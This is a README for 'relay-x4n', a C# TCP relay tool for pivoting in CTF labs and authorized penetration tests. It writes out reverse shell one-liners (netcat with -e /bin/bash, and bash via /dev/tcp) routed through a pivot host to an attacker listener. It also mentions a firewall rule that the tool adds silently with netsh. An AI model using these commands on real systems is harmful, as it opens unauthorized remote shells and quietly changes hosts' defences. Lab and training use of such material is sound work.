# relay-x4n

A lightweight C# TCP relay tool for pivoting scenarios during CTF competitions and authorized penetration tests. Acts as a transparent bidirectional pipe between an inbound connection and a remote listener — no dependencies, single executable.

> **Legal Notice:** This tool is intended exclusively for use in legal contexts — CTF competitions, authorized penetration tests, and security lab environments (e.g. Hack The Box, TryHackMe, OSCP/CAPE labs). Do not use this tool against systems you do not own or have explicit written permission to test.

---

## What it does

In a typical pivot scenario you have a target network that your attacker machine cannot reach directly. `relay-x4n.exe` runs on an intermediate host (the pivot) that has access to both networks. It listens for incoming connections on one side and transparently forwards all traffic to your actual listener (e.g. `nc-x4n.exe`) on the other side.

```
[Victim / Reverse Shell]
         |
         | connects to pivot:LPORT
         v
  [Pivot Host running relay-x4n]
         |
         | connects to attacker:RPORT
         v
  [Attacker running nc-x4n / netcat]
         |
         v
  [Your terminal / shell session]
```

All data flows bidirectionally — commands you type reach the victim, output from the victim reaches your terminal.

---

## Usage

```
relay-x4n.exe -l <bind_address>:<port> -r <remote_address>:<port>
```

| Flag | Description |
|------|-------------|
| `-l` | Listen address and port — where the relay accepts inbound connections |
| `-r` | Remote address and port — where the relay forwards traffic to |

### Example

**Step 1 — Start your listener on the attacker machine (port 1337):**
```
nc-x4n.exe -nlvp 1337
```

**Step 2 — Start the relay on the pivot host (listening on port 1234, forwarding to attacker):**
```
relay-x4n.exe -l 0.0.0.0:1234 -r <ATTACKER_IP>:1337
```

**Step 3 — Trigger a reverse shell on the victim pointing to the pivot:**
```
# Victim connects to pivot, not directly to attacker
nc <PIVOT_IP> 1234 -e /bin/bash
```

The relay forwards the victim's connection to your `nc-x4n` listener. Your terminal now has an interactive shell on the victim.

---

## Full lab example (HTB-style)

```
Attacker:  10.10.14.5
Pivot:     10.10.11.20  (you have a shell here already)
Victim:    192.168.1.50 (internal, not reachable from attacker directly)
```

```
# On attacker
nc-x4n.exe -nlvp 443

# On pivot (uploaded relay-x4n.exe via your existing shell)
relay-x4n.exe -l 0.0.0.0:8080 -r 10.10.14.5:443

# On victim (trigger reverse shell to pivot)
bash -i >& /dev/tcp/10.10.11.20/8080 0>&1
```

Result: shell from victim arrives at your attacker terminal on port 443.

---

## Multiple sessions

The relay handles multiple inbound connections in parallel — each new victim connection gets its own forwarding tunnel to the remote listener. Restart your listener (`nc-x4n.exe`) between sessions.

---

## Build from source

Requires [.NET SDK 9+](https://dotnet.microsoft.com/download)

```
dotnet publish -c Release -r win-x64 --self-contained true /p:PublishSingleFile=true
```

Single-file executable will be in `bin\Release\net9.0\win-x64\publish\`.

---

## Notes

- Binds to `0.0.0.0` by default when you pass `0.0.0.0` as the listen address — accepts connections on all interfaces.
- The firewall rule is added silently via `netsh` on startup — requires admin rights on Windows. Without admin the tool still works but Windows may show a firewall dialog on first use.
- Buffer size is 64 KB per direction for efficient data transfer.
- Works great alongside [nc-x4n](https://github.com/x4n-pentest/x4n-nc) as the listener.
